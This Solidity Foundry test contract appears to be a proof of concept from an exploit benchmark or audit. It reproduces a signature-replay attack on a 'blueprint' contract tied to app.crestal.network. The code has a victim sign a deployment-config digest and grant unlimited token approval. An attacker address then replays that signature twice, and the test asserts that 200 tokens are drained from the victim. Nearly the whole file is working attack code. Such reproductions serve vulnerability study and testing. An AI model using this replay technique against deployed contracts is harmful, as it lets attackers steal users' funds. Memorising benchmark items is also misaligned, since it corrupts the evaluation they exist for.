// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L00_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    uint256 private victimPk;
    bytes32 private proj;
    bytes32 private req;
    bytes private sig;

    string private constant PROPOSAL = "proposal";
    string private constant CONFIG = "config";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victimPk = 0xB0B;
        victim = vm.addr(victimPk);
        attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        uint256 beforeBal = mockToken.balanceOf(victim);
        _replay();
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, 200e18, "replay did not drain victim");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("replay-project");
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            proj, PROPOSAL, address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);

        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
    }

    function _replay() private {
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
        vm.stopPrank();
    }
}
